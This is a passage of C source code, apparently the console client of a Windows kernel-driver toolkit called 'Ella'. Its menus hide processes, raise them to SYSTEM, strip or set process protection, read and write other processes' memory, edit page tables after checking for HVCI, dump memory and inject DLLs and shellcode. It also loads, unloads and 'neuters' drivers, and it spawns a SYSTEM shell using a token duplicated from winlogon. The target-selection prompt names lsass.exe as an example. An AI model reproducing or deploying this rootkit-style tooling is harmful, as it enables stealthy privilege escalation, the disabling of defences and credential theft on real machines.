    r.Action = add ? 1u : 0u; DWORD ret = 0;
    return DeviceIoControl(g_driverDev, IOCTL_SET_DENY_PATH, &r, sizeof(r), NULL, 0, &ret, NULL);
}
BOOL ClearDenyList(void) {
    if (g_driverDev == INVALID_HANDLE_VALUE) return FALSE;
    DWORD ret = 0;
    return DeviceIoControl(g_driverDev, IOCTL_CLEAR_DENY, NULL, 0, NULL, 0, &ret, NULL);
}
static void LogToggle(void) {
    if (g_driverDev == INVALID_HANDLE_VALUE) { printf("[-] Driver not open\n"); return; }
    ULONG enable = g_LogToFile ? 0 : 1; DWORD ret = 0;
    if (DeviceIoControl(g_driverDev, IOCTL_SET_LOG_ENABLED, &enable, sizeof(enable), NULL, 0, &ret, NULL)) {
        g_LogToFile = (enable != 0);
        printf("[+] Driver file logging %s\n", g_LogToFile ? "ON" : "OFF");
        if (g_LogToFile) printf("    Log file: C:\\Windows\\Temp\\Ella.log\n");
    }
    else printf("[-] Failed to toggle logging: %lu\n", GetLastError());
}

int DiscoverDLLs(void) {
    char pat[MAX_PATH]; snprintf(pat, sizeof(pat), "%s\\*.dll", TEMP_DIR);
    WIN32_FIND_DATAA fd; HANDLE h = FindFirstFileA(pat, &fd);
    if (h == INVALID_HANDLE_VALUE) return 0;
    g_dllCount = 0;
    do {
        if (g_dllCount >= MAX_DLLS) break;
        if (fd.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY) continue;
        if (_stricmp(fd.cFileName, "bowser.dll") == 0) continue;
        snprintf(g_dlls[g_dllCount], MAX_PATH, "%s\\%s", TEMP_DIR, fd.cFileName);
        g_dllCount++;
    } while (FindNextFileA(h, &fd));
    FindClose(h); return g_dllCount;
}
void GetProcessName(DWORD pid, wchar_t* out, size_t n) {
    HANDLE s = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (s == INVALID_HANDLE_VALUE) { wcscpy_s(out, n, L"<unknown>"); return; }
    PROCESSENTRY32 pe; pe.dwSize = sizeof(pe); wcscpy_s(out, n, L"<unknown>");
    if (Process32First(s, &pe))
        do { if (pe.th32ProcessID == pid) { wcscpy_s(out, n, pe.szExeFile); break; } } while (Process32Next(s, &pe));
    CloseHandle(s);
}
DWORD FindPidByName(const wchar_t* name) {
    HANDLE s = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (s == INVALID_HANDLE_VALUE) return 0;
    PROCESSENTRY32 pe; pe.dwSize = sizeof(pe); DWORD f = 0;
    if (Process32First(s, &pe)) {
        do {
            if (_wcsicmp(pe.szExeFile, name) == 0) { f = pe.th32ProcessID; break; }
            size_t el = wcslen(pe.szExeFile);
            if (el > 4 && _wcsicmp(pe.szExeFile + el - 4, L".exe") == 0) {
                WCHAR alt[MAX_PATH]; wcsncpy_s(alt, MAX_PATH, pe.szExeFile, el - 4); alt[el - 4] = 0;
                if (_wcsicmp(alt, name) == 0) { f = pe.th32ProcessID; break; }
            }
        } while (Process32Next(s, &pe));
    }
    CloseHandle(s); return f;
}
DWORD ResolveProcess(const char* in) {
    while (*in == ' ' || *in == '\t') in++;
    if (!*in) return 0;
    BOOL num = TRUE;
    for (const char* p = in; *p; p++) if (!isdigit((unsigned char)*p)) { num = FALSE; break; }
    if (num) return strtoul(in, NULL, 0);
    wchar_t w[MAX_PATH];
    if (mbstowcs(w, in, MAX_PATH) == (size_t)-1) return 0;
    w[MAX_PATH - 1] = 0;
    return FindPidByName(w);
}
static BOOL DosPathToNtSuffix(const wchar_t* dosPath, wchar_t* out, size_t outCch) {
    if (!dosPath || !out || outCch < 2) return FALSE;
    const wchar_t* p = dosPath;
    if (wcsncmp(p, L"\\\\?\\", 4) == 0) p += 4;
    if (!(iswalpha(p[0]) && p[1] == L':')) return FALSE;
    p += 2;
    if (*p != L'\\') return FALSE;
    if (wcsstr(p, L"..")) return FALSE;
    wcsncpy_s(out, outCch, p, _TRUNCATE);
    return TRUE;
}

/* Returns 1 = HVCI running, 0 = not running, -1 = unknown */
static int CheckHvci(void) {
    FILE* pipe = _popen(
        "powershell -NoProfile -Command \""
        "(Get-CimInstance -ClassName Win32_DeviceGuard "
        "-Namespace root\\Microsoft\\Windows\\DeviceGuard)"
        ".SecurityServicesRunning -contains 2\"", "r");
    if (!pipe) return -1;

    char buf[16] = { 0 };
    int ret = -1;
    if (fgets(buf, sizeof(buf), pipe)) {
        if (strstr(buf, "True"))  ret = 1;
        if (strstr(buf, "False")) ret = 0;
    }
    _pclose(pipe);
    return ret;
}

/* Returns TRUE if the caller may proceed with a page-table write */
static BOOL ConfirmPteWriteAllowed(const char* what) {
    int hvci = CheckHvci();
    if (hvci == 1) {
        printf("\n[!] HVCI (Memory Integrity) is enabled.\n");
        printf("    Writes that change executable permissions will be blocked\n");
        printf("    by the hypervisor. Writable / NX-only changes may still\n");
        printf("    succeed depending on the target page.\n");
        printf("    Continue with %s? [y/N]: ", what);
        char a = ReadChar();
        printf("\n");
        return (a == 'y' || a == 'Y');
    }
    if (hvci == -1) {
        printf("[i] Could not determine HVCI status (run elevated).\n");
    }
    return TRUE;
}

static int CmpProcEntryByPid(const void* a, const void* b) {
    const PROCESSENTRY32W* pa = (const PROCESSENTRY32W*)a;
    const PROCESSENTRY32W* pb = (const PROCESSENTRY32W*)b;
    if (pa->th32ProcessID < pb->th32ProcessID) return -1;
    if (pa->th32ProcessID > pb->th32ProcessID) return  1;
    return 0;
}

static int SnapshotProcesses(PROCESSENTRY32W* out, int max) {
    int n = 0;
    HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (snap == INVALID_HANDLE_VALUE) return 0;
    PROCESSENTRY32W pe = { 0 };
    pe.dwSize = sizeof(pe);
    if (Process32FirstW(snap, &pe)) {
        do {
            if (pe.th32ProcessID == 0) continue;
            if (n < max) out[n++] = pe;
        } while (Process32NextW(snap, &pe));
    }
    CloseHandle(snap);
    qsort(out, n, sizeof(out[0]), CmpProcEntryByPid);
    return n;
}

/* ================================================================ */
/* Process Viewer — task-manager style table + per-row actions      */
/* ================================================================ */


void ProcessViewerMenu(void) {
    PROCESSENTRY32W procs[512];
    int nprocs = SnapshotProcesses(procs, 512);
    int sel = 0;

    for (;;) {
        system("cls");
        printf("=== PROCESS VIEWER ===  %d processes\n", nprocs);
        printf("================================================================\n");
        printf("  %-4s %-8s %-8s %-10s %s\n",
            "#", "PID", "PPID", "Threads", "Name");
        printf("  %-4s %-8s %-8s %-10s %s\n",
            "----", "------", "------", "-------", "----");

        int start = (sel > 15) ? sel - 15 : 0;
        int end = start + 20;
        if (end > nprocs) end = nprocs;

        for (int i = start; i < end; i++) {
            char name[260] = { 0 };
            WideCharToMultiByte(CP_ACP, 0, procs[i].szExeFile, -1,
                name, sizeof(name), NULL, NULL);
            printf("  %s%-4d %-8lu %-8lu %-10lu %s\n",
                (i == sel) ? ">" : " ",
                i + 1,
                procs[i].th32ProcessID,
                procs[i].th32ParentProcessID,
                procs[i].cntThreads,
                name);
        }
        if (nprocs > 20)
            printf("  ... showing %d-%d of %d (use [N]/[P] to scroll)\n",
                start + 1, end, nprocs);

        printf("================================================================\n");
        if (nprocs > 0 && sel < nprocs) {
            char selname[260] = { 0 };
            WideCharToMultiByte(CP_ACP, 0, procs[sel].szExeFile, -1,
                selname, sizeof(selname), NULL, NULL);
            printf("  Selected: [%d] PID %lu  %s\n",
                sel + 1, procs[sel].th32ProcessID, selname);
        }
        printf("----------------------------------------------------------------\n");
        printf("  [R] Refresh  [N] Next  [P] Prev  [G] Go to PID [I] Input Name/PID\n");
        printf("  [1] VAD map   [2] Read   [3] Write\n");
        printf("  [4] PTE read  [5] PTE edit   [6] Kill   [7] Modules\n");
        printf("  [8] Suspend   [9] Resume\n");
        printf("  [H] Hide      [U] Unhide\n");
        printf("  [E] Elevate   [D] De-elevate\n");
        printf("  [P] Protect   [O] Unprotect\n");
        printf("  [F] Show flags\n");
        printf("  [X] Dump memory  [J] Inject DLL\n");
        printf("  [A] All actions (ProcessMenu)\n");
        printf("  [B] Back\n");
        printf("> ");

        char c = ReadChar();

        if (c == 'B' || c == 'b') return;

        /* Navigation */
        if (c == 'R' || c == 'r') {
            nprocs = SnapshotProcesses(procs, 512);
            if (sel >= nprocs) sel = nprocs - 1;
            if (sel < 0) sel = 0;
            continue;
        }
        if (c == 'N' || c == 'n') {
            if (nprocs > 0) { sel++; if (sel >= nprocs) sel = 0; }
            continue;
        }
        if (c == 'P' || c == 'p') {
            if (nprocs > 0) { sel--; if (sel < 0) sel = nprocs - 1; }
            continue;
        }
        if (c == 'G' || c == 'g') {
            char tmp[16];
            printf("PID: "); ReadLine(tmp, sizeof(tmp));
            DWORD want = (DWORD)strtoul(tmp, NULL, 0);
            for (int i = 0; i < nprocs; i++) {
                if (procs[i].th32ProcessID == want) { sel = i; break; }
            }
            continue;
        }
        if (c == 'I' || c == 'i') {
            char query[64] = { 0 };
            printf("PID or Name: ");
            ReadLine(query, sizeof(query));
            TrimStr(query);

            if (!query[0]) continue;

            /* If the first character is a digit, treat it as a PID */
            if (query[0] >= '0' && query[0] <= '9') {
                DWORD want = (DWORD)strtoul(query, NULL, 0);
                for (int i = 0; i < nprocs; i++) {
                    if (procs[i].th32ProcessID == want) {
                        sel = i;
                        break;
                    }
                }
            }
            /* Otherwise, treat it as a name substring match */
            else {
                char qlow[64];
                strncpy_s(qlow, sizeof(qlow), query, _TRUNCATE);
                _strlwr_s(qlow, sizeof(qlow));

                BOOLEAN found = FALSE;
                for (int i = 0; i < nprocs; i++) {
                    char nlow[260] = { 0 };
                    WideCharToMultiByte(CP_ACP, 0, procs[i].szExeFile, -1,
                        nlow, sizeof(nlow), NULL, NULL);
                    _strlwr_s(nlow, sizeof(nlow));

                    if (strstr(nlow, qlow)) {
                        sel = i;
                        found = TRUE;
                        break; /* Stops at the first match */
                    }
                }
                if (!found) {
                    printf("[-] No process matching '%s' found.\n", query);
                    system("pause");
                }
            }
            continue;
        }
        if (c == 'A' || c == 'a') { ProcessMenu(); continue; }

        /* Everything below operates on the selected row */
        if (nprocs == 0 || sel >= nprocs) continue;
        DWORD pid = procs[sel].th32ProcessID;
        const wchar_t* pname = procs[sel].szExeFile;

        /* [1] VAD map */
        if (c == '1') {
            if (pid == 4) {
                printf("\n[-] PID 4 (System) has no user-mode VAD.\n");
                system("pause");
                continue;
            }
            if (!EllaOpen()) { system("pause"); continue; }
            HANDLE pidH = (HANDLE)(ULONG_PTR)pid;
            DWORD outSize = sizeof(VAD_MAP_RES) + sizeof(VAD_ENTRY) * 1024;
            PVAD_MAP_RES res = (PVAD_MAP_RES)malloc(outSize);
            if (res) {
                DWORD br = 0;
                if (DeviceIoControl(g_driverDev, IOCTL_GET_VAD_MAP,
                    &pidH, sizeof(pidH),
                    res, outSize, &br, NULL)) {
                    printf("\n--- VAD for PID %lu (%lu regions) ---\n",
                        pid, res->Count);
                    printf("  %-4s %-18s %-12s %-6s %s\n",
                        "#", "Base", "Size", "Prot", "P W U X");
                    for (ULONG i = 0; i < res->Count; i++) {
                        VAD_ENTRY* e = &res->Entries[i];
                        printf("  %-4lu 0x%016llX 0x%08llX %-6s %d %d %d %d\n",
                            i + 1,
                            (unsigned long long)e->BaseAddress,
                            (unsigned long long)e->Size,
                            ProtStr(e->Protection),
                            e->Present, e->Writable, e->User, e->Executable);
                    }
                }
                else {
                    printf("[-] VAD IOCTL failed: %lu\n", GetLastError());
                }
                free(res);
            }
            system("pause");
            continue;
        }

        /* [2] Read / [3] Write */
        if (c == '2' || c == '3') {
            ULONG_PTR addr = (ULONG_PTR)ReadULLHex("Address (hex): ", 0);
            UINT32 size = (UINT32)ReadULLHex("Size (hex): ", 0x10);
            if (size == 0 || size > 0x100000) {
                printf("bad size\n");
                system("pause");
                continue;
            }
            if (c == '2') {
                PBYTE buf = (PBYTE)malloc(size);
                if (buf) {
                    if (EllaMemReadEx((HANDLE)(ULONG_PTR)pid, addr, buf, size)) {
                        for (UINT32 k = 0; k < size; k++) {
                            if (k % 16 == 0) printf("\n%016llX  ", addr + k);
                            printf("%02X ", buf[k]);
                        }
                        printf("\n");
                    }
                    else {
                        printf("[-] read failed: %lu\n", GetLastError());
                    }
                    free(buf);
                }
            }
            else {
                printf("Hex bytes: ");
                char line[4096];
                ReadLine(line, sizeof(line));
                PBYTE in = (PBYTE)calloc(size, 1);
                if (in) {
                    UINT32 n = 0; char* p = line;
                    while (n < size) {
                        while (*p == ' ' || *p == '\t') p++;
                        if (!*p || *p == '\n') break;
                        char* end = NULL;
                        unsigned long v = strtoul(p, &end, 16);
                        if (end == p) break;
                        in[n++] = (BYTE)(v & 0xFF);
                        p = end;
                    }
                    if (EllaMemWriteEx((HANDLE)(ULONG_PTR)pid, addr, in, n))
                        printf("[+] wrote %u bytes\n", n);
                    else
                        printf("[-] write failed: %lu\n", GetLastError());
                    free(in);
                }
            }
            system("pause");
            continue;
        }

        /* [4] PTE read */
        if (c == '4') {
            ULONG_PTR addr = (ULONG_PTR)ReadULLHex("Address (hex): ", 0);
            if (!EllaOpen()) { system("pause"); continue; }
            PTE_REQ req = { 0 };
            PTE_RES res = { 0 };
            DWORD br = 0;
            req.Pid = (HANDLE)(ULONG_PTR)pid;
            req.VirtualAddress = addr;
            if (DeviceIoControl(g_driverDev, IOCTL_PTE_READ,
                &req, sizeof(req),
                &res, sizeof(res), &br, NULL))
                PrintPteState("PTE", &res);
            else
                printf("[-] IOCTL failed: %lu\n", GetLastError());
            system("pause");
            continue;
        }

        /* [5] PTE editor */
        if (c == '5') {
            if (EllaOpen()) PteEditFlow(g_driverDev);
            system("pause");
            continue;
        }

        /* [6] Kill */
        if (c == '6') {
            if (pid == 4) {
                printf("\n[-] cannot kill System\n");
            }
            else {
                HANDLE h = OpenProcess(PROCESS_TERMINATE, FALSE, pid);
                if (!h) {
                    printf("\n[-] OpenProcess failed: %lu\n", GetLastError());
                }
                else {
                    if (TerminateProcess(h, 1))
                        printf("\n[+] terminated PID %lu\n", pid);
                    else
                        printf("[-] TerminateProcess failed: %lu\n", GetLastError());
                    CloseHandle(h);
                }
            }
            system("pause");
            nprocs = SnapshotProcesses(procs, 512);
            if (sel >= nprocs) sel = nprocs - 1;
            if (sel < 0) sel = 0;
            continue;
        }

        /* [7] Modules */
        if (c == '7') {
            printf("\n[i] Module lookup: use [1] VAD and [4] PTE read on a region base.\n");
            system("pause");
            continue;
        }

        /* [8] Suspend  [9] Resume */
        if (c == '8') { SuspendCb(pid, pname, NULL); system("pause"); continue; }
        if (c == '9') { ResumeCb(pid, pname, NULL);  system("pause"); continue; }

        /* [H] Hide  [U] Unhide */
        if (c == 'H' || c == 'h') {
            HideCb(pid, pname, NULL);
            nprocs = SnapshotProcesses(procs, 512);
            if (sel >= nprocs) sel = nprocs - 1;
            system("pause");
            continue;
        }
        if (c == 'U' || c == 'u') {
            UnhideCb(pid, pname, NULL);
            nprocs = SnapshotProcesses(procs, 512);
            if (sel >= nprocs) sel = nprocs - 1;
            system("pause");
            continue;
        }

        /* [E] Elevate  [D] De-elevate */
        if (c == 'E' || c == 'e') {
            ElevateCb(pid, pname, NULL);
            system("pause");
            continue;
        }
        if (c == 'D' || c == 'd') {
            DeElevateCb(pid, pname, NULL);
            system("pause");
            continue;
        }

        /* [P] Protect  [O] Unprotect */
        if (c == 'P' || c == 'p') {
            ProtCtx ctx = { ELLA_SELF_PROTECT_VALUE };
            ProtectCb(pid, pname, &ctx);
            system("pause");
            continue;
        }
        if (c == 'O' || c == 'o') {
            ProtCtx ctx = { 0 };
            ProtectCb(pid, pname, &ctx);
            system("pause");
            continue;
        }

        /* [F] Show flags */
        if (c == 'F' || c == 'f') {
            ULONG flags = GetProcessFlags(pid);
            UCHAR prot = 0;
            BOOL haveProt = GetProtectionByte(pid, &prot);
            printf("\n  PID %lu  flags=%08X  H=%d P=%d S=%d E=%d",
                pid, flags,
                !!(flags & PFLAG_HIDDEN),
                !!(flags & PFLAG_PROTECTED),
                !!(flags & PFLAG_SUSPENDED),
                !!(flags & PFLAG_ELEVATED));
            if (haveProt) printf("  prot=%02X\n", prot);
            else          printf("  prot=?\n");
            system("pause");
            continue;
        }

        /* [X] Dump memory */
        if (c == 'X' || c == 'x') {
            DumpCb(pid, pname, NULL);
            system("pause");
            continue;
        }

        /* [J] Inject DLL */
        if (c == 'J' || c == 'j') {
            if (g_dllCount == 0) DiscoverDLLs();
            if (g_dllCount == 0) {
                printf("\n[-] No DLLs in %s\n", TEMP_DIR);
                system("pause");
                continue;
            }
            char tmp[16];
            printf("\nDLL index (-1=all): ");
            ReadLine(tmp, sizeof(tmp));
            InjectCtx ctx = { atoi(tmp) };
            InjectCb(pid, pname, &ctx);
            system("pause");
            continue;
        }
    }
}





/* ================================================================ */
/* Multi-target infrastructure                                     */
/* ================================================================ */
static void TL_Init(TARGET_LIST* l) { l->v = NULL; l->n = 0; l->cap = 0; }
static void TL_Free(TARGET_LIST* l) { free(l->v); l->v = NULL; l->n = 0; l->cap = 0; }
static BOOL TL_Has(const TARGET_LIST* l, DWORD pid) {
    for (size_t i = 0; i < l->n; i++) if (l->v[i].pid == pid) return TRUE;
    return FALSE;
}
static BOOL TL_Add(TARGET_LIST* l, DWORD pid, const wchar_t* name) {
    if (pid == 0 || TL_Has(l, pid)) return FALSE;
    if (l->n == l->cap) {
        size_t nc = l->cap ? l->cap * 2 : 16;
        TARGET* nv = (TARGET*)realloc(l->v, nc * sizeof(TARGET));
        if (!nv) return FALSE;
        l->v = nv; l->cap = nc;
    }
    l->v[l->n].pid = pid;
    if (name) wcsncpy_s(l->v[l->n].name, MAX_PATH, name, _TRUNCATE);
    else GetProcessName(pid, l->v[l->n].name, MAX_PATH);
    l->n++;
    return TRUE;
}
int FindPidsByName(const wchar_t* name, TARGET_LIST* out) {
    int added = 0;
    HANDLE s = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (s == INVALID_HANDLE_VALUE) return 0;
    PROCESSENTRY32W pe; pe.dwSize = sizeof(pe);
    if (Process32FirstW(s, &pe)) {
        do {
            BOOL match = (_wcsicmp(pe.szExeFile, name) == 0);
            if (!match) {
                size_t el = wcslen(pe.szExeFile);
                if (el > 4 && _wcsicmp(pe.szExeFile + el - 4, L".exe") == 0) {
                    WCHAR alt[MAX_PATH];
                    wcsncpy_s(alt, MAX_PATH, pe.szExeFile, el - 4);
                    match = (_wcsicmp(alt, name) == 0);
                }
            }
            if (match && TL_Add(out, pe.th32ProcessID, pe.szExeFile)) added++;
        } while (Process32NextW(s, &pe));
    }
    CloseHandle(s);
    return added;
}
static int ParseTargets(const char* in, TARGET_LIST* out) {
    int added = 0;
    char buf[4096];
    strncpy_s(buf, sizeof(buf), in, _TRUNCATE);
    char* ctx = NULL;
    for (char* tok = strtok_s(buf, ",", &ctx); tok; tok = strtok_s(NULL, ",", &ctx)) {
        while (*tok == ' ' || *tok == '\t') tok++;
        size_t L = strlen(tok);
        while (L && (tok[L - 1] == ' ' || tok[L - 1] == '\t')) tok[--L] = 0;
        if (!L) continue;
        BOOL isPid = TRUE;
        for (char* p = tok; *p; p++) if (!isdigit((unsigned char)*p)) { isPid = FALSE; break; }
        if (isPid) {
            DWORD pid = (DWORD)strtoul(tok, NULL, 0);
            if (TL_Add(out, pid, NULL)) added++;
        }
        else {
            wchar_t w[MAX_PATH];
            if (mbstowcs(w, tok, MAX_PATH) == (size_t)-1) continue;
            w[MAX_PATH - 1] = 0;
            int n = FindPidsByName(w, out);
            if (n == 0) printf("    [!] no live process matches '%s'\n", tok);
            added += n;
        }
    }
    return added;
}
static int CollectAllProcesses(TARGET_LIST* out) {
    int added = 0;
    HANDLE s = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (s == INVALID_HANDLE_VALUE) return 0;
    PROCESSENTRY32W pe; pe.dwSize = sizeof(pe);
    if (Process32FirstW(s, &pe)) {
        do { if (TL_Add(out, pe.th32ProcessID, pe.szExeFile)) added++; } while (Process32NextW(s, &pe));
    }
    CloseHandle(s);
    return added;
}
static void ForEachTarget(const TARGET_LIST* l, TargetActionFn fn, void* ctx, const char* verb) {
    if (l->n == 0) { printf("[-] No targets.\n"); return; }
    int ok = 0, fail = 0;
    for (size_t i = 0; i < l->n; i++) {
        DWORD pid = l->v[i].pid;
        wchar_t nm[MAX_PATH];
        GetProcessName(pid, nm, MAX_PATH);
        BOOL r = fn(pid, nm, ctx);
        printf("    %s %-8lu %-30ls %ls\n",
            r ? "[+]" : "[-]", pid, nm, r ? L"OK" : L"FAILED");
        if (r) ok++; else fail++;
    }
    printf("[*] %s: %d ok, %d failed of %zu\n", verb, ok, fail, l->n);
}
static BOOL TargetSetPrompt(TARGET_LIST* out) {
    TL_Init(out);
    printf("Target selection:\n");
    printf("  [1] Single PID or name\n");
    printf("  [2] Multiple (CSV, e.g. 1234,lsass.exe,notepad)\n");
    printf("  [3] By image name (all matching instances)\n");
    printf("  [A] All processes\n");
    printf("  [B] Back\n");
    printf("Select > ");
    char c = ReadChar();
    char line[4096];
    if (c == 'b' || c == 'B' || c == 0) return FALSE;
    if (c == '1' || c == '2' || c == '3') {
        printf("%s: ", c == '1' ? "PID or name" : (c == '2' ? "CSV of PIDs/names" : "Image name(s), CSV"));
        ReadLine(line, sizeof(line)); TrimStr(line);
        if (!line[0] || ParseTargets(line, out) == 0) {
            printf("[-] Nothing resolved\n"); TL_Free(out); return FALSE;
        }
        return TRUE;
    }
    if (c == 'a' || c == 'A') {
        int n = CollectAllProcesses(out);
        printf("[*] Collected %d process(es)\n", n);
        return n > 0;
    }
    return FALSE;
}

/* ================================================================ */
/* Callbacks                                                       */
/* ================================================================ */
static BOOL KillCb(DWORD pid, const wchar_t* nm, void* c) { (void)nm; (void)c; return KillProcessK(pid); }
static BOOL SuspendCb(DWORD pid, const wchar_t* nm, void* c) { (void)nm; (void)c; return SuspendProcessK(pid); }
static BOOL ResumeCb(DWORD pid, const wchar_t* nm, void* c) { (void)nm; (void)c; return ResumeProcessK(pid); }
static BOOL HideCb(DWORD pid, const wchar_t* nm, void* c) { (void)nm; (void)c; return HideProcess(pid); }
static BOOL UnhideCb(DWORD pid, const wchar_t* nm, void* c) { (void)nm; (void)c; return UnhideProcess(pid); }
static BOOL ElevateCb(DWORD pid, const wchar_t* nm, void* c) { (void)nm; (void)c; return ElevateProcess(pid); }
static BOOL DeElevateCb(DWORD pid, const wchar_t* nm, void* c) { (void)nm; (void)c; return DeElevateProcess(pid); }
static BOOL DumpCb(DWORD pid, const wchar_t* nm, void* c) { (void)nm; (void)c; return DumpProcess(pid); }
static BOOL ProtectCb(DWORD pid, const wchar_t* nm, void* c) { (void)nm; return SetProcessProtection(pid, ((ProtCtx*)c)->prot); }
static BOOL InjectCb(DWORD pid, const wchar_t* nm, void* c) { (void)nm; return InjectDLLs(pid, ((InjectCtx*)c)->idx); }
static BOOL ShellcodeUserCb(DWORD pid, const wchar_t* nm, void* c) { (void)nm; return InjectShellcodeUser(pid, ((ShellcodeCtx*)c)->binPath); }

/* ================================================================ */
/* Launch process                                                  */
/* ================================================================ */
void LaunchProcessMenu(void) {
    system("cls");
    char line[512];
    printf("=== Launch process ===\n");
    printf("Command line: ");
    ReadLine(line, sizeof(line));
    TrimStr(line);
    if (!line[0]) return;
    printf("Elevate to SYSTEM? [y/N]: ");
    char yn[8]; ReadLine(yn, sizeof(yn));
    BOOL elevate = (yn[0] == 'y' || yn[0] == 'Y');

    STARTUPINFOA si = { sizeof(si) };
    PROCESS_INFORMATION pi = { 0 };
    if (!CreateProcessA(NULL, line, NULL, NULL, FALSE,
        CREATE_NEW_CONSOLE, NULL, NULL, &si, &pi)) {
        printf("[-] CreateProcess failed: %lu\n", GetLastError());
        system("pause");
        return;
    }
    if (elevate) {
        PROC_REQ r = { 0 };
        r.Pid = (HANDLE)(ULONG_PTR)pi.dwProcessId;
        DWORD ret = 0;
        if (!DeviceIoControl(g_driverDev, IOCTL_ELEVATE_PROCESS, &r, sizeof(r), NULL, 0, &ret, NULL)) {
            printf("[-] Elevate failed: %lu (child stays as-is)\n", GetLastError());
        }
        else {
            printf("[+] Child elevated to SYSTEM\n");
        }
    }
    printf("[+] Launched PID %lu\n", pi.dwProcessId);
    CloseHandle(pi.hThread);
    CloseHandle(pi.hProcess);
    system("pause");
}

static BOOL SpawnWithSystemToken(LPCWSTR commandLine) {
    /* 1. Enable SeDebugPrivilege — needed to open winlogon.exe. */
    if (!EnablePrivilege(L"SeDebugPrivilege")) {
        printf("EnablePrivilege(SeDebugPrivilege) failed: %lu\n", GetLastError());
        return FALSE;
    }

    /* 2. Find a SYSTEM process. */
    DWORD sysPid = FindSystemProcessPid(L"winlogon.exe");
    if (sysPid == 0) sysPid = FindSystemProcessPid(L"services.exe");
    if (sysPid == 0) {
        printf("No SYSTEM process found\n");
        return FALSE;
    }

    /* 3. Open it, get its token, duplicate as primary. */
    HANDLE hSysProc = OpenProcess(PROCESS_QUERY_INFORMATION, FALSE, sysPid);
    if (!hSysProc) {
        printf("OpenProcess(%lu) failed: %lu\n", sysPid, GetLastError());
        return FALSE;
    }

    HANDLE hSysToken = NULL;
    if (!OpenProcessToken(hSysProc, TOKEN_DUPLICATE | TOKEN_QUERY, &hSysToken)) {
        printf("OpenProcessToken failed: %lu\n", GetLastError());
        CloseHandle(hSysProc);
        return FALSE;
    }

    HANDLE hDupToken = NULL;
    if (!DuplicateTokenEx(hSysToken,
        TOKEN_ALL_ACCESS,
        NULL,
        SecurityImpersonation,
        TokenPrimary,
        &hDupToken)) {
        printf("DuplicateTokenEx failed: %lu\n", GetLastError());
        CloseHandle(hSysToken);
        CloseHandle(hSysProc);
        return FALSE;
    }

    CloseHandle(hSysToken);
    CloseHandle(hSysProc);

    /* ============================================================== */
    /* SESSION-0 FIX: reassign the token to our interactive session.  */
    /* ============================================================== */
    if (EnablePrivilege(L"SeTcbPrivilege")) {
        DWORD sessionId = 0;
        if (ProcessIdToSessionId(GetCurrentProcessId(), &sessionId)) {
            if (!SetTokenInformation(hDupToken, TokenSessionId,
                &sessionId, sizeof(sessionId))) {
                printf("SetTokenInformation(TokenSessionId) failed: %lu\n", GetLastError());
                /* Non-fatal — proceed anyway and let CreateProcessAsUserW
                   report the real failure if it happens. */
            }
        }
    }
    else {
        printf("Warning: SeTcbPrivilege not available — shell may fail if\n"
            "         the SYSTEM token is in a different session.\n");
    }

    /* ============================================================== */
    /* Also enable the privileges CreateProcessAsUserW needs for      */
    /* an external token.                                             */
    /* ============================================================== */
    EnablePrivilege(L"SeAssignPrimaryTokenPrivilege");
    EnablePrivilege(L"SeIncreaseQuotaPrivilege");

    /* 4. Create the process with the duplicated token. */
    STARTUPINFOW si = { sizeof(si) };
    PROCESS_INFORMATION pi = { 0 };

    WCHAR cmdLine[MAX_PATH * 2];
    wcsncpy_s(cmdLine, _countof(cmdLine), commandLine, _TRUNCATE);

    BOOL ok = CreateProcessAsUserW(
        hDupToken,
        NULL,
        cmdLine,
        NULL, NULL,
        FALSE,
        CREATE_NEW_CONSOLE,
        NULL,
        NULL,
        &si, &pi);

    CloseHandle(hDupToken);

    if (!ok) {
        printf("CreateProcessAsUserW failed: %lu\n", GetLastError());
        return FALSE;
    }

    printf("SYSTEM shell spawned (PID %lu)\n", pi.dwProcessId);
    CloseHandle(pi.hThread);
    CloseHandle(pi.hProcess);
    return TRUE;
}

/* ================================================================ */
/* Drivers                                                         */
/* ================================================================ */
void DriversList(void) {
    ULONG cap = 512;
    size_t sz = sizeof(ULONG) * 2 + cap * sizeof(DRV_ENTRY);
    PDRV_LIST_HDR hdr = (PDRV_LIST_HDR)malloc(sz);
    if (!hdr) { printf("Out of memory\n"); return; }
    DWORD bytes = 0;
    if (!DeviceIoControl(g_driverDev, IOCTL_DRV_LIST, NULL, 0, hdr, (DWORD)sz, &bytes, NULL)) {
        printf("List failed: %lu\n", GetLastError()); free(hdr); return;
    }
    printf("%-32s %-8s %-8s %-6s %-6s %s\n", "Service", "Type", "Start", "Loaded", "Neuter", "ImagePath");
    printf("%-32s %-8s %-8s %-6s %-6s %s\n", "-------", "----", "-----", "------", "------", "---------");
    for (ULONG i = 0; i < hdr->Count; i++) {
        PDRV_ENTRY e = &hdr->Entries[i];
        printf("%-32ws %-8lu %-8lu %-6s %-6s %ws\n",
            e->ServiceName, e->Type, e->Start,
            e->Loaded ? "yes" : "no", e->Neutered ? "yes" : "no", e->ImagePath);
    }
    free(hdr);
}
void DriversLoad(void) {
    DRV_REQ r = { 0 };
    char nameA[DRV_NAME_LEN], pathA[DRV_PATH_LEN];
    printf("Service name: "); ReadLine(nameA, sizeof(nameA));
    printf("Image path (NT): "); ReadLine(pathA, sizeof(pathA));
    MultiByteToWideChar(CP_ACP, 0, nameA, -1, r.Name, DRV_NAME_LEN);
    MultiByteToWideChar(CP_ACP, 0, pathA, -1, r.Path, DRV_PATH_LEN);
    r.Flags = 1; DWORD bytes = 0;
    if (DeviceIoControl(g_driverDev, IOCTL_DRV_LOAD, &r, sizeof(r), NULL, 0, &bytes, NULL)) printf("Load OK\n");
    else printf("Load failed: %lu\n", GetLastError());
}
void DriversUnload(void) {
    DRV_REQ r = { 0 };
    char nameA[DRV_NAME_LEN];
    printf("Service name to unload: "); ReadLine(nameA, sizeof(nameA));
    MultiByteToWideChar(CP_ACP, 0, nameA, -1, r.Name, DRV_NAME_LEN);
    DWORD bytes = 0;
    if (DeviceIoControl(g_driverDev, IOCTL_DRV_UNLOAD, &r, sizeof(r), NULL, 0, &bytes, NULL)) printf("Unload OK\n");
    else printf("Unload failed: %lu\n", GetLastError());
}
void DriversNeuter(void) {
    DRV_REQ r = { 0 };
    char nameA[DRV_NAME_LEN];
